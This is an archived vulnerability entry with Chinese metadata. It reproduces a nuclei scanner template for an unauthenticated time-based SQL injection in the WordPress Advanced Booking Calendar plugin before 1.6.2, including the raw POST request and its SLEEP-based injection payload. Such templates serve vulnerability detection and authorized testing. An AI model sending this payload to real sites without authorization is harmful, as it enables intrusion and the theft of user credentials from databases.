---
title: 'advanced-booking-calendar-sqli: Advanced Booking Calendar < 1.6.2 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Advanced Booking Calendar
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/advanced-booking-calendar-sqli.yaml
biupoc_url: https://poc.biu.life/ti/moWevqlt87aX0S0QwYO-xY4snO7Da2Q7zr7sxKy_SH9blZ33VHF3JeuydC-sbX4N6FxliIWhRT2ac27ktXTgTcVz8_N1cQEOagrL5aDadnLE62hhkHSUoR-I
references:
- https://wpscan.com/vulnerability/bac7b590-70de-45b3-bdc2-19f90524ca39/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/advanced-booking-calendar/advanced-booking-calendar-161-unauthenticated-sql-injection
- https://patchstack.com/database/wordpress/plugin/advanced-booking-calendar/vulnerability/wordpress-advanced-booking-calendar-plugin-1-6-1-unauthenticated-sql-injection-sqli-vulnerability
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-advanced-booking-calendar-sql-injection-1-6-1
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-advanced-booking-calendar-sql-injection-1-6-1/
- https://wpscan.com/plugin/advanced-booking-calendar/
- https://nvd.nist.gov/vuln/detail/CVE-2022-1006
- https://www.cve.org/CVERecord?id=CVE-2022-45822
---

# advanced-booking-calendar-sqli: Advanced Booking Calendar < 1.6.2 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/moWevqlt87aX0S0QwYO-xY4snO7Da2Q7zr7sxKy_SH9blZ33VHF3JeuydC-sbX4N6FxliIWhRT2ac27ktXTgTcVz8_N1cQEOagrL5aDadnLE62hhkHSUoR-I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Advanced Booking Calendar
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The AJAX action abc_booking_getBookingResult, available to both authenticated and Unauthenticated users did not sanitise the calendarId parameter which was then concatenated to a SQL statement, leading an unauthenticated SQL injection issue. This could be used to retrieve information from the database, such as users' hashed password, username and email address.

## PoC

```yaml
id: advanced-booking-calendar-sqli

info:
  name: Advanced Booking Calendar < 1.6.2 - SQL Injection
  author: theamanrawat
  severity: critical
  description: |
    The AJAX action abc_booking_getBookingResult, available to both authenticated and Unauthenticated users did not sanitise the calendarId parameter which was then concatenated to a SQL statement, leading an unauthenticated SQL injection issue. This could be used to retrieve information from the database, such as users' hashed password, username and email address.
  remediation: Fixed in version 1.6.2
  reference:
    - https://wpscan.com/vulnerability/bac7b590-70de-45b3-bdc2-19f90524ca39
    - https://wordpress.org/plugins/advanced-booking-calendar/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
  tags: time-based-sqli,sqli,wpscan,wordpress,wp-plugin,wp,advanced-booking-calendar,unauthenticated,vuln

http:
  - raw:
      - |
        @timeout: 10s
        POST /wp-admin/admin-ajax.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        calendarId=1)+AND+(SELECT+2065+FROM+(SELECT(SLEEP(6)))jtGw)+AND+(5440=5440&from=2010-05-05&to=2010-05-09&action=abc_booking_getBookingResult

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "abc-result-header")'
        condition: and
# digest: 490a0046304402203db9ea4a41a4789a09b0b3c6dbf841a08ca74a8038b6021c834408b02501f72402201f4248dc9b1766d527ff5d64f4eccfbac976c56dc37586a8a47e55eeb2cfa274:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_advanced-booking-calendar-sqli-advanced-booking-calendar-1-6-2-sql-injection.yaml`](../../pocs/2025/2025_advanced-booking-calendar-sqli-advanced-booking-calendar-1-6-2-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/advanced-booking-calendar-sqli.yaml
- https://wpscan.com/vulnerability/bac7b590-70de-45b3-bdc2-19f90524ca39/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/advanced-booking-calendar/advanced-booking-calendar-161-unauthenticated-sql-injection
- https://patchstack.com/database/wordpress/plugin/advanced-booking-calendar/vulnerability/wordpress-advanced-booking-calendar-plugin-1-6-1-unauthenticated-sql-injection-sqli-vulnerability
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-advanced-booking-calendar-sql-injection-1-6-1
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-advanced-booking-calendar-sql-injection-1-6-1/
- https://wpscan.com/plugin/advanced-booking-calendar/
- https://nvd.nist.gov/vuln/detail/CVE-2022-1006
- https://www.cve.org/CVERecord?id=CVE-2022-45822
